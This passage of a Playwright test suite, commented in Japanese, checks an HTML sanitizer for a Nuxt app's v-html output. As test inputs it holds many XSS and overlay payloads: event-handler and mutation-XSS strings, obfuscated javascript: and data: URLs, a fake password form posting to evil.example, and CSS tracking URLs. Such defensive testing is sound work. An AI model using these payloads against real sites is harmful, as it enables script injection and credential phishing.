import path from 'node:path'
import { test, expect, type Page } from '@playwright/test'
import { build } from 'esbuild'
import { marked } from 'marked'
import type { SanitizeOptions as Options } from './sanitize-harness'

/**
 * CMP-261227-0406 試練: v-html に渡す HTML の消毒規則（AC-1〜6・10・11）。
 *
 * happy-dom では実 DOMPurify が正しく動かないため、app/utils/sanitizeHtml.ts を esbuild で束ね、
 * 空ページの実 Chromium に注入して呼ぶ。Nuxt dev サーバー・ログイン・API には依存しない。
 * 期待値は許可表の独立した写しで、実装の sanitizePolicy.ts は参照しない（同じ誤りを共有しないため）。
 */

// 認証状態のファイルに依存させない。
test.use({ storageState: { cookies: [], origins: [] } })

let harnessScript = ''

test.beforeAll(async () => {
  const app = path.resolve(process.cwd(), 'app')
  const result = await build({
    stdin: {
      contents: `
        export { sanitizeHtml } from '~/utils/sanitizeHtml'
        import DOMPurify from 'dompurify'
        import { useMarkdownRenderer } from '~/composables/useMarkdownRenderer'
        export const defaultPurify = DOMPurify
        export const { renderMarkdown, renderMarkdownWithHeadings } = useMarkdownRenderer()
      `,
      resolveDir: process.cwd(),
      loader: 'ts',
    },
    bundle: true,
    write: false,
    format: 'iife',
    globalName: '__sanitizeHarness',
    platform: 'browser',
    alias: { '~': app, '@': app },
    define: { 'import.meta.server': 'false', 'import.meta.client': 'true' },
    logLevel: 'silent',
  })
  harnessScript = result.outputFiles[0]!.text
})

/** Tailwind の枠外を覆える class 相当。class が残れば実際に覆う。 */
const PAGE = `<!doctype html><html><head><style>
  body { margin: 0; }
  #body { width: 320px; margin: 200px 0 0 40px; }
  #outside { display: block; width: 200px; height: 40px; }
  .fixed { position: fixed } .absolute { position: absolute } .sticky { position: sticky } .relative { position: relative }
  .inset-0 { inset: 0 } .top-0 { top: 0 } .z-50 { z-index: 50 } .bg-white { background: #fff }
  .w-screen { width: 100vw } .h-screen { height: 100vh } .-mt-96 { margin-top: -24rem }
</style></head><body><button id="outside">枠外の操作</button><div id="body"></div></body></html>`

test.beforeEach(async ({ page }) => {
  // 負例の外部 URL へ実際に通信しない。
  await page.route('**/*', (route) => route.abort())
  await page.setContent(PAGE)
  await page.addScriptTag({ content: harnessScript })
})

function sanitize(page: Page, dirty: string | null | undefined, options?: Options): Promise<string> {
  return page.evaluate(([d, o]) => window.__sanitizeHarness.sanitizeHtml(d, o ?? undefined), [dirty, options] as const)
}

/** 消毒後の HTML から selector の全要素の属性を {名前: 値} で読む（不活性な文書で解析する）。 */
function attributesOf(page: Page, html: string, selector: string): Promise<Record<string, string>[]> {
  return page.evaluate(([h, s]) => {
    const doc = new DOMParser().parseFromString(h, 'text/html')
    return [...doc.body.querySelectorAll(s)].map((el) =>
      Object.fromEntries([...el.attributes].map((a) => [a.name, a.value])),
    )
  }, [html, selector] as const)
}

/** 許可表に反するものを列挙する。空なら合格。 */
function violations(page: Page, html: string): Promise<string[]> {
  return page.evaluate((h) => {
    const elements = new Set(
      ('p br hr h1 h2 h3 h4 h5 h6 ul ol li a strong b em i u s del ins sub sup mark small code pre kbd blockquote q '
        + 'span div table thead tbody tfoot tr th td caption colgroup col img figure figcaption details summary dl dt dd '
        + 'video source audio font center input').split(' '),
    )
    const media = ['src', 'controls', 'preload', 'width', 'height']
    const attributes: Record<string, string[]> = {
      a: ['href', 'title'],
      img: ['src', 'alt', 'title', 'width', 'height'],
      video: [...media, 'poster'],
      audio: media,
      source: ['src', 'type'],
      code: ['class'],
      th: ['align', 'colspan', 'rowspan'],
      td: ['align', 'colspan', 'rowspan'],
      ol: ['start'],
      font: ['color'],
      details: ['open'],
      input: ['type', 'checked', 'disabled'],
    }
    const color = '(?:[a-z]+|#(?:[0-9a-f]{3}|[0-9a-f]{4}|[0-9a-f]{6}|[0-9a-f]{8})|(?:rgb|hsl)a?\\([\\d.,%\\s/]+\\))'
    const styles: Record<string, RegExp> = {
      color: new RegExp(`^${color}$`, 'i'),
      'background-color': new RegExp(`^${color}$`, 'i'),
      'text-align': /^(left|center|right|justify|start|end)$/i,
      'font-weight': /^(normal|bold|bolder|lighter|[1-9]00)$/i,
      'font-style': /^(normal|italic|oblique)$/i,
      'text-decoration': /^(none|underline|line-through|overline)$/i,
      'text-decoration-line': /^(none|underline|line-through|overline)$/i,
    }
    const found: string[] = []
    const doc = new DOMParser().parseFromString(h, 'text/html')
    if (doc.head.childElementCount) found.push(`head: ${doc.head.innerHTML}`)
    for (const el of doc.body.querySelectorAll('*')) {
      const tag = el.localName
      if (!elements.has(tag)) {
        found.push(`<${tag}>`)
        continue
      }
      if (tag === 'input' && (el.getAttribute('type') !== 'checkbox' || !el.hasAttribute('disabled'))) {
        found.push('<input> が押せない checkbox でない')
      }
      for (const { name, value } of el.attributes) {
        if (name === 'style') {
          const declarations = value.split(';').map((d) => d.trim()).filter(Boolean)
          if (!declarations.length) found.push(`<${tag}> 空の style`)
          for (const declaration of declarations) {
            const at = declaration.indexOf(':')
            const property = declaration.slice(0, at).trim().toLowerCase()
            if (!styles[property]?.test(declaration.slice(at + 1).trim())) found.push(`<${tag}> style ${declaration}`)
          }
          continue
        }
        if (!attributes[tag]?.includes(name)) {
          found.push(`<${tag} ${name}>`)
          continue
        }
        if (['width', 'height', 'start', 'colspan', 'rowspan'].includes(name) && !/^\d+$/.test(value)) {
          found.push(`<${tag} ${name}=${value}>`)
        }
        if (name === 'class' && !/^language-[\w+#.-]+$/.test(value)) found.push(`<${tag} class=${value}>`)
        if (['href', 'src', 'poster'].includes(name)) {
          // 解析後の実効スキームで判定する（ブラウザが制御文字を取り除いた後の姿）。
          const protocol = new URL(value, 'https://base.example/dir/').protocol
          const allowed = name === 'href' ? ['http:', 'https:', 'mailto:', 'tel:'] : ['http:', 'https:']
          if (!allowed.includes(protocol)) found.push(`<${tag} ${name}=${value}>`)
        }
      }
    }
    return found
  }, html)
}

/** 消毒後の HTML を実際に画面へ入れ、枠外を覆わず、スクリプトが動かないことを確かめる。 */
async function expectHarmlessWhenRendered(page: Page, html: string): Promise<void> {
  const result = await page.evaluate(async (h) => {
    window.__xss = undefined
    const body = document.getElementById('body')!
    body.innerHTML = h
    // 通常のリンクは押すとページを離れるだけなので除き、javascript: のリンクは押して動かないことを見る。
    for (const el of body.querySelectorAll<HTMLElement>('*:not(a[href])')) el.dispatchEvent(new MouseEvent('click', { cancelable: true }))
    for (const el of body.querySelectorAll('a')) if (el.protocol === 'javascript:') el.click()
    await new Promise((resolve) => setTimeout(resolve, 30))
    const outside = document.getElementById('outside')!
    const { x, y, width, height } = outside.getBoundingClientRect()
    const positioned = [...body.querySelectorAll('*')]
      .filter((el) => ['fixed', 'absolute', 'sticky', 'relative'].includes(getComputedStyle(el).position))
      .map((el) => el.outerHTML)
    const covering = [...body.querySelectorAll('*')]
      .filter((el) => {
        const r = el.getBoundingClientRect()
        return r.left <= 0 && r.top <= 0 && r.right >= innerWidth && r.bottom >= innerHeight
      })
      .map((el) => el.outerHTML)
    const out = {
      positioned,
      covering,
      hit: document.elementFromPoint(x + width / 2, y + height / 2)?.id,
      outsideHeight: height,
      xss: window.__xss,
    }
    body.innerHTML = ''
    return out
  }, html)
  expect(result).toEqual({ positioned: [], covering: [], hit: 'outside', outsideHeight: 40, xss: undefined })
}

// ── AC-1 ───────────────────────────────────────────────────────────────

const FORBIDDEN_ELEMENTS: [string, string, string][] = [
  ['style 要素', '<p>前</p><style>#outside{height:0!important} body{display:none}</style>', 'style'],
  ['偽ログインの form と password', '<form action="https://evil.example/"><label>暗証<input type="password" name="p"></label><button>送信</button></form>', 'form,input,button,label'],
  ['type なしの input', '<input name="q" value="x">', 'input'],
  ['type=text の input', '<input type="text">', 'input'],
  ['type=image の input', '<input type="image" src="https://evil.example/a.png">', 'input'],
  ['type=radio の input', '<input type="radio" checked>', 'input'],
  ['textarea', '<textarea>入力</textarea>', 'textarea'],
  ['select と option', '<select><option>甲</option></select>', 'select,option'],
  ['button', '<button type="submit">押す</button>', 'button'],
  ['fieldset と legend', '<fieldset><legend>題</legend></fieldset>', 'fieldset,legend'],
  ['開いた dialog', '<dialog open>再ログインしてください</dialog>', 'dialog'],
  ['iframe', '<iframe src="https://evil.example/"></iframe>', 'iframe'],
  ['srcdoc の iframe', '<iframe srcdoc="<script>parent.__xss=1</script>"></iframe>', 'iframe'],
  ['object と embed', '<object data="https://evil.example/"></object><embed src="https://evil.example/">', 'object,embed'],
  ['link・meta・base', '<link rel="stylesheet" href="https://evil.example/a.css"><meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/">', 'link,meta,base'],
  ['script', '<script>window.__xss=1</script>', 'script'],
  ['template と slot', '<template><p>中</p></template><slot name="a"></slot>', 'template,slot'],
  ['svg', '<svg><circle r="5"/><style>#outside{height:0}</style></svg>', 'svg,circle,style'],
  ['math', '<math><mi>x</mi></math>', 'math,mi'],
  ['イメージマップ', '<map name="m"><area href="https://evil.example/" shape="default"></map>', 'map,area'],
  ['marquee と独自要素', '<marquee>流れる</marquee><x-evil>独自</x-evil>', 'marquee,x-evil'],
  ['noscript', '<noscript><p>代替</p></noscript>', 'noscript'],
]

for (const [name, dirty, selector] of FORBIDDEN_ELEMENTS) {
  test(`AC-1: ${name}を残さない`, async ({ page }) => {
    const html = await sanitize(page, `<p>正当な文</p>${dirty}<p>続きの文</p>`)
    expect(await attributesOf(page, html, selector)).toHaveLength(0)
    expect(await violations(page, html)).toEqual([])
    expect(html).toContain('<p>正当な文</p>')
    expect(html).toContain('<p>続きの文</p>')
    await expectHarmlessWhenRendered(page, html)
  })
}

test('AC-1: checkbox は disabled を強制し、checked だけを引き継ぐ', async ({ page }) => {
  const html = await sanitize(
    page,
    '<input type="checkbox" checked name="n" value="v" id="i" form="f" onclick="window.__xss=1" style="color:red" class="fixed"><input type="checkbox">',
  )
  const inputs = await attributesOf(page, html, 'input')
  expect(inputs.map((a) => Object.keys(a).sort())).toEqual([['checked', 'disabled', 'type'], ['disabled', 'type']])
  expect(inputs.map((a) => a.type)).toEqual(['checkbox', 'checkbox'])
})

// ── AC-2 ───────────────────────────────────────────────────────────────

const COVERING: [string, string][] = [
  ['Tailwind の fixed inset-0', '<div class="fixed inset-0 z-50 bg-white">偽の画面</div>'],
  ['Tailwind の absolute', '<p class="absolute inset-0 z-50 bg-white w-screen h-screen">偽の画面</p>'],
  ['Tailwind の sticky・relative・負の余白', '<div class="sticky top-0 z-50">上</div><div class="relative -mt-96 h-screen w-screen bg-white">上</div>'],
  ['code に混ぜた class', '<code class="language-ts fixed inset-0 z-50 bg-white">x</code>'],
  ['style の position:fixed', '<div style="position:fixed;inset:0;z-index:9999;background:#fff">偽の画面</div>'],
  ['許可値と並べた position', '<div style="color:red;position:fixed;top:0;left:0;width:100vw;height:100vh">偽の画面</div>'],
  ['CSS エスケープした position', '<div style="p\\6fsition:fixed;inset:0;background:#fff">偽の画面</div>'],
  ['コメントを挟んだ position', '<div style="position:/**/fixed;inset:0;background:#fff">偽の画面</div>'],
  ['負の余白と transform', '<div style="margin-top:-400px;height:900px;width:200vw;transform:translate(-50px)">偽の画面</div>'],
  ['リンクを覆いにする', '<a href="https://evil.example/" class="fixed inset-0 z-50">続きを読む</a>'],
]

for (const [name, dirty] of COVERING) {
  test(`AC-2: ${name}で枠外を覆えない`, async ({ page }) => {
    const html = await sanitize(page, dirty)
    expect(await violations(page, html)).toEqual([])
    await expectHarmlessWhenRendered(page, html)
  })
}

test('AC-2: 画面の部品として振る舞わせる属性を全要素から落とす', async ({ page }) => {
  const attrs = 'class="fixed" id="app" name="login" data-testid="x" data-p-index="1" aria-label="偽" aria-hidden="true" role="dialog" tabindex="0" '
    + 'popover popovertarget="p" popovertargetaction="show" contenteditable="true" draggable="true" hidden inert accesskey="s" slot="s" dir="rtl" '
    + 'lang="en" background="https://evil.example/b.png" target="_blank" usemap="#m" autoplay loop autofocus onclick="window.__xss=1" onpointerover="window.__xss=1"'
  for (const tag of ['p', 'div', 'span', 'h1', 'ul', 'a', 'details', 'video', 'audio', 'img', 'table', 'code', 'font']) {
    const html = await sanitize(page, `<${tag} ${attrs}>文</${tag}>`)
    expect.soft(await attributesOf(page, html, tag), tag).toEqual([{}])
  }
})

test('AC-2: is 属性の値は残らない', async ({ page }) => {
  const html = await sanitize(page, '<p is="x-evil">文</p><a is="x-evil" href="/a">x</a>')
  // 属性そのものは DOMPurify の仕様で空の値として残る（sanitizeHtml.ts の注記）。
  expect(await attributesOf(page, html, 'p, a')).toEqual([{ is: '' }, { is: '', href: '/a' }])
})

// ── AC-3 ───────────────────────────────────────────────────────────────

for (const dirty of [
  '<h1 id="__NUXT_DATA__">題</h1>',
  '<h2 id="h-題">題</h2>',
  '<p id="outside">x</p>',
  '<a name="__nuxt" id="__nuxt">x</a>',
  '<img name="getElementById" id="cookie">',
]) {
  test(`AC-3: 書き手の id・name を残さない ${dirty}`, async ({ page }) => {
    const html = await sanitize(page, dirty)
    const all = await attributesOf(page, html, '*')
    expect(all).toHaveLength(1)
    expect(all.flatMap((a) => Object.keys(a)).filter((n) => n === 'id' || n === 'name')).toEqual([])
  })
}

test('AC-3: Markdown の見出しは接頭辞つきの生成 id を持ち、書き手の id・Nuxt の id と衝突しない', async ({ page }) => {
  const markdown = [
    '# \\_\\_NUXT_DATA\\_\\_',
    '',
    '## はじめに',
    '',
    '### A & B **強調**',
    '',
    '<h1 id="__NUXT_DATA__">生HTMLの見出し</h1>',
    '',
    '<p id="__nuxt">段落</p>',
  ].join('\n')
  const { html, headings } = await page.evaluate((m) => window.__sanitizeHarness.renderMarkdownWithHeadings(m), markdown)
  const plain = await page.evaluate((m) => window.__sanitizeHarness.renderMarkdown(m), markdown)
  const ids = (await attributesOf(page, html, '[id]')).map((a) => a.id!)
  expect(ids.filter((id) => !id.startsWith('h-'))).toEqual([])
  expect(ids).toEqual((await attributesOf(page, plain, '[id]')).map((a) => a.id))
  expect(headings.map((h) => h.text)).toEqual(expect.arrayContaining(['__NUXT_DATA__', 'はじめに']))
  // 目次の各項目は、本文の見出しを必ず指す。
  expect(headings.length).toBeGreaterThanOrEqual(3)
  expect(headings.filter((h) => !ids.includes(h.id))).toEqual([])
})

// ── AC-4 ───────────────────────────────────────────────────────────────

test('AC-4: marked のチェックリストの checkbox と checked が残る', async ({ page }) => {
  const html = await sanitize(page, marked.parse('- [x] 済み\n- [ ] 未了\n') as string)
  const inputs = await attributesOf(page, html, 'li input')
  expect(inputs).toEqual([{ type: 'checkbox', checked: '', disabled: '' }, { type: 'checkbox', disabled: '' }])
  expect(html).toContain('済み')
})

test('AC-4: marked の表の align が残る', async ({ page }) => {
  const html = await sanitize(page, marked.parse('| 左 | 中 | 右 | 無 |\n|:--|:-:|--:|---|\n| a | b | c | d |\n') as string)
  const expected = [{ align: 'left' }, { align: 'center' }, { align: 'right' }, {}]
  expect(await attributesOf(page, html, 'table thead tr th')).toEqual(expected)
  expect(await attributesOf(page, html, 'table tbody tr td')).toEqual(expected)
})

for (const lang of ['ts', 'c++', 'c#', 'objective-c', 'asp.net']) {
  test(`AC-4: marked のコードの言語 language-${lang} が残る`, async ({ page }) => {
    const html = await sanitize(page, marked.parse(`\`\`\`${lang}\nconst a = "<b>"\n\`\`\`\n`) as string)
    expect(await attributesOf(page, html, 'pre > code')).toEqual([{ class: `language-${lang}` }])
    expect(html).toContain('&lt;b&gt;')
  })
}

for (const value of ['fixed', 'language-ts fixed', 'hljs language-ts', 'language-', 'language-a/b', 'xlanguage-ts']) {
  test(`AC-4: code の class="${value}" は許可した形でないので残さない`, async ({ page }) => {
    const [code] = await attributesOf(page, await sanitize(page, `<code class="${value}">x</code>`), 'code')
    // 複数の語から language-* だけを拾う実装も、class ごと落とす実装も許す。
    expect(['', 'language-ts']).toContain(code!.class ?? '')
  })
}

test('AC-4: marked のメール自動リンクと URL 自動リンクが残る', async ({ page }) => {
  const html = await sanitize(page, marked.parse('<foo@example.com> と bar@example.com と https://example.com/a?b=1&c=2 を参照') as string)
  expect(await attributesOf(page, html, 'a')).toEqual([
    { href: 'mailto:foo@example.com' },
    { href: 'mailto:bar@example.com' },
    { href: 'https://example.com/a?b=1&c=2' },
  ])
})

test('AC-4: 目次ボタンが挿入する details・summary・内部リンクが残る', async ({ page }) => {
  const md = '<details>\n<summary>目次</summary>\n\n- [はじめに](#h-はじめに)\n  - [詳細](#h-詳細)\n\n</details>\n\n# はじめに\n'
  const html = await sanitize(page, marked.parse(md) as string)
  expect(await attributesOf(page, html, 'details > summary')).toEqual([{}])
  const links = await attributesOf(page, html, 'details > ul a')
  expect(links.map((a) => decodeURIComponent(a.href!))).toEqual(['#h-はじめに', '#h-詳細'])
  expect(await attributesOf(page, await sanitize(page, '<details open><summary>s</summary></details>'), 'details')).toEqual([{ open: '' }])
})

test('AC-4: marked の見出し・強調・引用・画像・番号付きリストがそのまま残る', async ({ page }) => {
  const md = '# 一\n\n## 二\n\n**太** *斜* ~~消~~ `code`\n\n> 引用\n\n3. 三\n4. 四\n\n---\n\n![図](https://example.com/a.png "題")\n\n[参照](/about "説明")\n'
  const dirty = marked.parse(md) as string
  const html = await sanitize(page, dirty)
  const shape = (value: string) => page.evaluate((h) => {
    const doc = new DOMParser().parseFromString(h, 'text/html')
    return [...doc.body.querySelectorAll('*')].map((el) => [
      el.localName,
      Object.fromEntries([...el.attributes].map((a) => [a.name, a.value])),
      el.children.length ? '' : el.textContent,
    ])
  }, value)
  expect(await shape(html)).toEqual(await shape(dirty))
})

test('AC-4: 許可した要素がすべて残る', async ({ page }) => {
  const samples: [string, string][] = [
    ['p,strong,b,em,i,u,s,del,ins,sub,sup,mark,small,code,kbd,q,span,font,br', '<p><strong>a</strong><b>a</b><em>a</em><i>a</i><u>a</u><s>a</s><del>a</del><ins>a</ins><sub>a</sub><sup>a</sup><mark>a</mark><small>a</small><code>a</code><kbd>a</kbd><q>a</q><span>a</span><font>a</font><br></p>'],
    ['h1,h2,h3,h4,h5,h6,hr,div,center,blockquote,pre', '<h1>a</h1><h2>a</h2><h3>a</h3><h4>a</h4><h5>a</h5><h6>a</h6><hr><div>a</div><center>a</center><blockquote>a</blockquote><pre>a</pre>'],
    ['ul,ol,li,dl,dt,dd,details,summary,figure,figcaption,img', '<ul><li>a</li></ul><ol></ol><dl><dt>a</dt><dd>a</dd></dl><details><summary>a</summary></details><figure><img src="/a.png"><figcaption>a</figcaption></figure>'],
    ['table,caption,colgroup,col,thead,tbody,tfoot,tr,th,td', '<table><caption>a</caption><colgroup><col></colgroup><thead><tr><th>a</th></tr></thead><tbody><tr><td>a</td></tr></tbody><tfoot><tr></tr></tfoot></table>'],
    ['video,audio,source,a', '<video src="/a.mp4"></video><audio><source src="/a.mp3"></audio><a href="/x">a</a>'],
  ]
  for (const [tags, dirty] of samples) {
    const html = await sanitize(page, dirty)
    for (const tag of tags.split(',')) {
      expect.soft(await attributesOf(page, html, tag), tag).not.toHaveLength(0)
    }
  }
})

const KEPT_ATTRIBUTES: [string, string, Record<string, string>][] = [
  ['a', '<a href="https://example.com/" title="題">x</a>', { href: 'https://example.com/', title: '題' }],
  ['img', '<img src="/a.png" alt="図" title="題" width="120" height="80">', { src: '/a.png', alt: '図', title: '題', width: '120', height: '80' }],
  ['video', '<video src="https://example.com/a.mp4" poster="/p.png" preload="none" width="320" height="180" controls></video>', { src: 'https://example.com/a.mp4', poster: '/p.png', preload: 'none', width: '320', height: '180', controls: '' }],
  ['audio', '<audio src="/a.mp3" preload="metadata" controls></audio>', { src: '/a.mp3', preload: 'metadata', controls: '' }],
  ['source', '<video><source src="/a.webm" type="video/webm"></video>', { src: '/a.webm', type: 'video/webm' }],
  ['td', '<table><tbody><tr><td align="right" colspan="2" rowspan="100">x</td></tr></tbody></table>', { align: 'right', colspan: '2', rowspan: '100' }],
  ['ol', '<ol start="5"><li>x</li></ol>', { start: '5' }],
  ['font', '<font color="red">x</font>', { color: 'red' }],
]
for (const [tag, dirty, expected] of KEPT_ATTRIBUTES) {
  test(`AC-4: ${tag} の許可した属性が残る`, async ({ page }) => {
    expect(await attributesOf(page, await sanitize(page, dirty), tag)).toEqual([expected])
  })
}

const DROPPED_ATTRIBUTES: [string, string][] = [
  ['img', '<img width="100%" height="10px">'],
  ['img', '<img width="-1" height="1e3">'],
  ['ol', '<ol start="-1"></ol>'],
  ['ol', '<ol start="x" type="a" reversed></ol>'],
  ['td', '<table><tbody><tr><td colspan="0" rowspan="101" width="5" height="5" bgcolor="red">x</td></tr></tbody></table>'],
  ['td', '<table><tbody><tr><td colspan="1000" rowspan="2x">x</td></tr></tbody></table>'],
  ['img', '<img srcset="https://evil.example/a.png 1x" sizes="100vw" loading="lazy" crossorigin ismap>'],
  ['p', '<p align="center" href="https://evil.example/" src="https://evil.example/" title="t">x</p>'],
  ['a', '<a rel="opener" download ping="https://evil.example/">x</a>'],
  ['audio', '<audio poster="/a.png"></audio>'],
  ['font', '<font face="x" size="7">x</font>'],
]
for (const [tag, dirty] of DROPPED_ATTRIBUTES) {
  test(`AC-2: 許可外の属性・値を落とす ${dirty.slice(0, 90)}`, async ({ page }) => {
    expect(await attributesOf(page, await sanitize(page, dirty), tag)).toEqual([{}])
  })
}

// ── AC-5 ───────────────────────────────────────────────────────────────

const ALLOWED_STYLES: [string, string][] = [
  ...['red', '#abc', '#abcd', '#a1b2c3', '#a1b2c3d4', 'rgb(1, 2, 3)', 'rgba(1, 2, 3, 0.5)', 'hsl(120, 50%, 50%)', 'hsla(120, 50%, 50%, 0.5)']
    .flatMap((v): [string, string][] => [['color', v], ['background-color', v]]),
  ...['left', 'center', 'right', 'justify', 'start', 'end'].map((v): [string, string] => ['text-align', v]),
  ...['normal', 'bold', 'bolder', 'lighter', '100', '400', '900'].map((v): [string, string] => ['font-weight', v]),
  ...['normal', 'italic', 'oblique'].map((v): [string, string] => ['font-style', v]),
  ...['none', 'underline', 'line-through', 'overline'].flatMap((v): [string, string][] => [['text-decoration', v], ['text-decoration-line', v]]),
]
test('AC-5: 許可した style の値がすべて残る', async ({ page }) => {
  for (const [property, value] of ALLOWED_STYLES) {
    const html = await sanitize(page, `<span style="${property}: ${value}">x</span>`)
    const [kept, wanted] = await page.evaluate(([h, p, v]) => {
      const el = new DOMParser().parseFromString(h, 'text/html').querySelector<HTMLElement>('span')!
      const reference = document.createElement('span')
      reference.style.setProperty(p, v)
      return [el.style.getPropertyValue(p), reference.style.getPropertyValue(p)]
    }, [html, property, value] as const)
    expect.soft(wanted, `${property}: ${value} の期待値`).not.toBe('')
    expect.soft(kept, `${property}: ${value}`).toBe(wanted)
    expect.soft(await violations(page, html), `${property}: ${value}`).toEqual([])
  }
})

const REJECTED_STYLES = [
  'color:var(--p-primary-color)',
  'color:url(https://evil.example/)',
  'background-color:url(https://evil.example/)',
  'color:expression(alert(1))',
  'color:rgb(var(--x),0,0)',
  'color:rgb(calc(1 + 1),2,3)',
  'color:#12',
  'color:#12345',
  'background:red',
  'background:url(https://evil.example/track.png)',
  'background-image:url(https://evil.example/track.png)',
  'text-decoration:underline 5000px red',
  'text-decoration:underline wavy',
  'text-decoration-line:underline overline',
  'text-decoration-thickness:5000px',
  'text-align:-webkit-center',
  'font-weight:450',
  'font-weight:1000',
  'font-style:oblique 40deg',
  'font-size:900px',
  'font:bold 900px serif',
  'line-height:900px',
  'letter-spacing:900px',
  'position:fixed',
  'display:none',
  'width:200vw',
  'margin:-500px',
  'transform:scale(50)',
  'box-shadow:0 0 0 9999px #fff',
  'outline:9999px solid #fff',
  'cursor:url(https://evil.example/c.cur),auto',
  'content:url(https://evil.example/c.png)',
  'list-style-image:url(https://evil.example/c.png)',
  '--p-primary-color:red',
  'all:unset',
  '',
]
for (const style of REJECTED_STYLES) {
  test(`AC-5: style="${style}" は style 属性ごと落とす`, async ({ page }) => {
    expect(await attributesOf(page, await sanitize(page, `<p style="${style}">x</p>`), 'p')).toEqual([{}])
  })
}

test('AC-5: 許可外の宣言だけを落とし、許可した宣言は残す', async ({ page }) => {
  const html = await sanitize(page, '<p style="position:fixed;color:red;background:url(https://evil.example/);text-align:center;z-index:9">x</p>')
  expect(await violations(page, html)).toEqual([])
  const style = await page.evaluate((h) => {
    const el = new DOMParser().parseFromString(h, 'text/html').querySelector('p')!
    return [el.style.color, el.style.textAlign]
  }, html)
  expect(style).toEqual(['red', 'center'])
})

test('AC-5: !important を残さない', async ({ page }) => {
  for (const style of ['color:red !important', 'color:red!important;text-align:center', 'text-decoration:underline ! important']) {
    const html = await sanitize(page, `<p style="${style}">x</p>`)
    expect.soft(html, style).not.toMatch(/important/i)
    expect.soft(await violations(page, html), style).toEqual([])
  }
})

// ── AC-6 ───────────────────────────────────────────────────────────────

const RELATIVE_URLS = ['/a/b', 'a/b.png', './a?b=1#c', '?q=1', '#h-x', '/a:b', '//cdn.example/x.png', 'http://example.com/a', 'https://example.com/a']
const BAD_URLS: [string, string][] = [
  ['javascript:', 'javascript:window.__xss=1'],
  ['大文字小文字の混在', 'JaVaScRiPt:window.__xss=1'],
  ['先頭の空白', '  javascript:window.__xss=1'],
  ['タブ', 'java&#9;script:window.__xss=1'],
  ['改行', 'java&#10;script:window.__xss=1'],
  ['名前付き実体', 'java&Tab;script&colon;window.__xss=1'],
  ['先頭の制御文字', '&#1;javascript:window.__xss=1'],
  ['コロン前の改行', 'javascript&#13;:window.__xss=1'],
  ['vbscript:', 'vbscript:msgbox(1)'],
  ['data: の画像', 'data:image/png;base64,iVBORw0KGgo='],
  ['data: の HTML', 'data:text/html,<script>parent.__xss=1</script>'],
  ['data: の SVG', 'data:image/svg+xml,%3Csvg/%3E'],
  ['タブを挟んだ data:', 'da&#9;ta:image/png;base64,iVBORw0KGgo='],
  ['blob:', 'blob:https://example.com/0-0'],
  ['file:', 'file:///etc/passwd'],
  ['ftp:', 'ftp://example.com/a'],
  ['独自スキーム', 'intent://evil#Intent;end'],
]
const URL_SLOTS: [string, string, (url: string) => string][] = [
  ['a', 'href', (u) => `<a href="${u}">x</a>`],
  ['img', 'src', (u) => `<img src="${u}">`],
  ['video', 'src', (u) => `<video src="${u}"></video>`],
  ['video', 'poster', (u) => `<video poster="${u}"></video>`],
  ['audio', 'src', (u) => `<audio src="${u}"></audio>`],
  ['source', 'src', (u) => `<video><source src="${u}"></video>`],
]
for (const [tag, attribute, build] of URL_SLOTS) {
  test(`AC-6: ${tag}[${attribute}] は http・https・相対を残す`, async ({ page }) => {
    for (const url of RELATIVE_URLS) {
      expect.soft(await attributesOf(page, await sanitize(page, build(url)), tag), url).toEqual([{ [attribute]: url }])
    }
  })
  test(`AC-6: ${tag}[${attribute}] の許可しないスキームを落とす`, async ({ page }) => {
    for (const [name, url] of BAD_URLS) {
      const html = await sanitize(page, build(url.replace(/"/g, '&quot;')))
      expect.soft(await attributesOf(page, html, tag), name).toEqual([{}])
      await expectHarmlessWhenRendered(page, html)
    }
  })
}

test('AC-6: mailto: と tel: は a[href] だけに許し、ほかのスキームは残さない', async ({ page }) => {
  expect(await attributesOf(page, await sanitize(page, '<a href="mailto:a@example.com">x</a>'), 'a')).toEqual([{ href: 'mailto:a@example.com' }])
  expect(await attributesOf(page, await sanitize(page, '<a href="tel:0312345678">x</a>'), 'a')).toEqual([{ href: 'tel:0312345678' }])
  for (const [tag, dirty] of [
    ['img', '<img src="tel:0312345678">'],
    ['img', '<img src="mailto:a@example.com">'],
    ['video', '<video poster="mailto:a@example.com"></video>'],
    ['a', '<a href="sms:0312345678">x</a>'],
  ] as const) {
    expect.soft(await attributesOf(page, await sanitize(page, dirty), tag), dirty).toEqual([{}])
  }
})

// ── AC-1・2・6 の合わせ技 ──────────────────────────────────────────────

test('AC-1/2/6: 解析のずれを突く入力でも、許可表に反するものが残らない', async ({ page }) => {
  for (const dirty of [
    '<img src=x onerror=window.__xss=1>',
    '<IMG SRC=x OnErRoR=window.__xss=1//',
    '<script >window.__xss=1</script >',
    '<script>window.__xss=1',
    '<scr<script>ipt>window.__xss=1</scr</script>ipt>',
    '<svg/onload=window.__xss=1>',
    '<svg><script>window.__xss=1</script></svg>',
    '<svg><foreignObject><img src=x onerror=window.__xss=1></foreignObject></svg>',
    '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.__xss=1&gt;">',
    '<form><math><mtext></form><form><mglyph><style></math><img src onerror=window.__xss=1>',
    '<table><td background="javascript:window.__xss=1"><input type=password></table>',
    '<details open ontoggle=window.__xss=1><summary>x</summary></details>',
    '<video autoplay onplay=window.__xss=1><source onerror=window.__xss=1 src=x></video>',
    '<div popover id=p class="fixed inset-0">x</div><button popovertarget=p>開く</button>',
    '<a href="/x"><style>a{position:fixed}</style><button formaction=javascript:window.__xss=1>x</button></a>',
    '<!--<img src="--><img src=x onerror=window.__xss=1//">',
    '<noscript><p title="</noscript><img src=x onerror=window.__xss=1>"></noscript>',
    '<xmp><p title="</xmp><img src=x onerror=window.__xss=1>"></xmp>',
    '<div style="background:red" class=fixed id=x data-a=b role=dialog><span class="absolute" style="color:red;top:0">x</span></div>',
  ]) {
    const html = await sanitize(page, dirty)
    expect.soft(await violations(page, html), dirty).toEqual([])
    await expectHarmlessWhenRendered(page, html)
  }
})

// ── AC-10（SVG） ───────────────────────────────────────────────────────

/** BE の SealGenerator が出す印影と同じ形（1〜2文字と5文字以上の配置）。 */
const SEAL_ATTRS = 'text-anchor="middle" dy="0.35em" fill="#CC0000" font-size="30" font-family="serif" font-weight="bold"'
const SEAL = '<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%" viewBox="0 0 100 100">'
  + '<circle cx="50" cy="50" r="45" fill="none" stroke="#CC0000" stroke-width="3" opacity="0.85"/>'
